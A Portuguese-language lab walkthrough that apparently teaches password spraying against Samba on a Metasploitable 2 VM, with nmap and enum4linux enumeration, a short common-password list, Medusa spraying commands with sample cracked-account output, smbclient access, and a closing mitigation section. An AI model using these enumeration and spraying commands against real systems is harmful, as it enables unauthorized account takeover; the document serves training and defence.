# Cenário 3 — Password Spraying em SMB

## Visão Geral

| Item | Detalhe |
|---|---|
| **Objetivo** | Realizar password spraying contra SMB com enumeração prévia de usuários |
| **Ferramentas** | enum4linux + Medusa |
| **Serviço Alvo** | Samba 3.x (portas 139/445) |
| **VM Atacante** | Kali Linux — 192.168.56.101 |
| **VM Alvo** | Metasploitable 2 — 192.168.56.102 |

---

## O que é Password Spraying?

**Password Spraying** é uma variação do ataque de força bruta onde:

- **Brute Force tradicional:** Muitas senhas → 1 usuário
- **Password Spraying:** Poucas senhas → Muitos usuários

A vantagem é **evitar bloqueios de conta** (account lockout), já que cada usuário recebe poucas tentativas. É um ataque mais "silencioso" e eficaz em ambientes corporativos onde usuários tendem a usar senhas fracas e padronizadas.

```
Brute Force:          Password Spraying:
admin:password1       admin:123456
admin:password2       user1:123456
admin:password3       user2:123456
admin:password4       service:123456
admin:password5       admin:password
...                   user1:password
(muitas senhas,       user2:password
 1 usuário)           service:password
                      (poucas senhas, muitos usuários)
```

---

## Etapa 1 — Reconhecimento

### 1.1 Verificar serviços SMB

```bash
# Scan nas portas SMB
nmap -sV -p 139,445 192.168.56.102
```

**Saída esperada:**
```
PORT    STATE SERVICE     VERSION
139/tcp open  netbios-ssn Samba smbd 3.X
445/tcp open  netbios-ssn Samba smbd 3.X
```

### 1.2 Informações detalhadas do SMB

```bash
# Scan com scripts NSE do Nmap para SMB
nmap --script smb-os-discovery,smb-enum-shares -p 445 192.168.56.102
```

---

## Etapa 2 — Enumeração de Usuários

### 2.1 Usando enum4linux

```bash
# Enumeração completa
enum4linux -a 192.168.56.102
```

### 2.2 Enumeração apenas de usuários

```bash
# Enumeração focada em usuários
enum4linux -U 192.168.56.102
```

**Saída esperada:**
```
 ============================
|    Users on 192.168.56.102 |
 ============================
index: 0x1 RID: 0x3e8 acb: 0x00000010 Account: msfadmin     Name: msfadmin
index: 0x2 RID: 0x3ea acb: 0x00000010 Account: user          Name: just a user
index: 0x3 RID: 0x3ec acb: 0x00000010 Account: service       Name: batch
index: 0x4 RID: 0x3f0 acb: 0x00000010 Account: postgres      Name: PostgreSQL
index: 0x5 RID: 0x3f2 acb: 0x00000010 Account: root          Name: root
index: 0x6 RID: 0x3f4 acb: 0x00000010 Account: sys           Name: sys
index: 0x7 RID: 0x3f6 acb: 0x00000010 Account: klog          Name: klog
index: 0x8 RID: 0x3f8 acb: 0x00000010 Account: nobody        Name: nobody
index: 0x9 RID: 0x3fa acb: 0x00000010 Account: dhcp          Name: dhcp
index: 0xa RID: 0x3fc acb: 0x00000010 Account: syslog        Name: syslog
```

### 2.3 Salvar os usuários enumerados

```bash
# Extrair apenas os nomes de usuário para um arquivo
enum4linux -U 192.168.56.102 | grep "Account:" | awk -F'Account: ' '{print $2}' | awk '{print $1}' > wordlists/usuarios-smb.txt
```

### 2.4 Enumeração de compartilhamentos

```bash
# Listar compartilhamentos SMB
enum4linux -S 192.168.56.102
```

**Saída esperada:**
```
 =========================================
|    Share Enumeration on 192.168.56.102  |
 =========================================
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
tmp             Disk      oh noes!
opt             Disk
IPC$            IPC       IPC Service
ADMIN$          IPC       IPC Service
```

> **Nota sobre a enumeração:** O fato do Samba permitir enumeração anônima de usuários já é uma vulnerabilidade significativa. Isso fornece ao atacante metade das credenciais necessárias (os nomes de usuário).

---

## Etapa 3 — Preparar o Password Spray

### Wordlist de senhas para spray (`wordlists/senhas-spray.txt`)

No password spraying, usamos **poucas senhas muito comuns**:

```
123456
password
admin
msfadmin
```

> Em ambientes corporativos, atacantes incluem variações sazonais como `Empresa2024!`, `Summer2024`, `Welcome1`, etc.

---

## Etapa 4 — Executar o Ataque com Medusa

```bash
# Password spraying em SMB com Medusa
medusa -h 192.168.56.102 -U wordlists/usuarios-smb.txt -P wordlists/senhas-spray.txt -M smbnt -t 2 -v 4
```

### Parâmetros

| Parâmetro | Descrição |
|---|---|
| `-h 192.168.56.102` | Host alvo |
| `-U wordlists/usuarios-smb.txt` | Usuários enumerados |
| `-P wordlists/senhas-spray.txt` | Poucas senhas comuns |
| `-M smbnt` | Módulo SMB (NT LM Authentication) |
| `-t 2` | Apenas 2 threads (simula spray lento/cauteloso) |
| `-v 4` | Verbosidade máxima |

> **Diferença importante:** Não usamos `-f` (stop at first found) aqui, porque queremos encontrar **todas** as contas comprometidas, não apenas a primeira.

### Saída Esperada

```
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks

ATTEMPT: [smbnt] Host: 192.168.56.102 User: msfadmin Password: 123456
ATTEMPT: [smbnt] Host: 192.168.56.102 User: user Password: 123456
ATTEMPT: [smbnt] Host: 192.168.56.102 User: service Password: 123456
...
ATTEMPT: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin

ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]

ATTEMPT: [smbnt] Host: 192.168.56.102 User: user Password: password
ATTEMPT: [smbnt] Host: 192.168.56.102 User: service Password: password
...
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: user Password: user [SUCCESS]

GENERAL: Medusa has finished.
```

---

## Etapa 5 — Validar os Acessos

### 5.1 Listar compartilhamentos com credenciais

```bash
# Validar acesso SMB com msfadmin
smbclient -L //192.168.56.102 -U msfadmin%msfadmin
```

**Saída:**
```
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
tmp             Disk      oh noes!
opt             Disk
IPC$            IPC       IPC Service
ADMIN$          IPC       IPC Service
```

### 5.2 Acessar um compartilhamento

```bash
# Conectar ao compartilhamento 'tmp'
smbclient //192.168.56.102/tmp -U msfadmin%msfadmin
```

```
smb: \> ls
smb: \> pwd
smb: \> quit
```

### 5.3 Usar smbmap para mapear permissões

```bash
# Verificar permissões em todos os compartilhamentos
smbmap -H 192.168.56.102 -u msfadmin -p msfadmin
```

---

## Etapa 6 — Análise Comparativa

### Brute Force vs Password Spraying

| Aspecto | Brute Force | Password Spraying |
|---|---|---|
| **Foco** | 1 usuário, muitas senhas | Muitos usuários, poucas senhas |
| **Velocidade** | Rápido por usuário | Lento e distribuído |
| **Detecção** | Fácil (muitas falhas/conta) | Difícil (poucas falhas/conta) |
| **Account Lockout** | Facilmente bloqueado | Evita o lockout |
| **Cenário ideal** | Senha de um alvo específico | Ambientes com muitos usuários |
| **Ferramenta** | Medusa, Hydra, John | Medusa, Spray, CrackMapExec |

---

## Mitigação

### Contra enumeração de usuários:

```bash
# No Samba — desabilitar enumeração anônima
# /etc/samba/smb.conf
[global]
   restrict anonymous = 2
   # 0 = sem restrição (padrão, vulnerável)
   # 1 = restrição parcial
   # 2 = sem acesso anônimo
```

### Contra password spraying:

| Medida | Descrição |
|---|---|
| **Política de senha forte** | Mínimo 12 caracteres, sem palavras comuns |
| **Smart Lockout** | Bloquear após falhas, mas com lógica inteligente |
| **MFA** | Mesmo com senha comprometida, o 2º fator protege |
| **Monitoramento de logs** | Alertar sobre padrões de spray (muitos usuários, poucas senhas) |
| **Honey tokens** | Contas "armadilha" que alertam quando são usadas |
| **Proibir senhas comuns** | Azure AD / AD permite bloquear senhas do Top 1000 |

### Monitorar no log do Samba:

```bash
# Verificar tentativas de autenticação
tail -f /var/log/samba/log.smbd
grep "authentication" /var/log/samba/log.*
```

---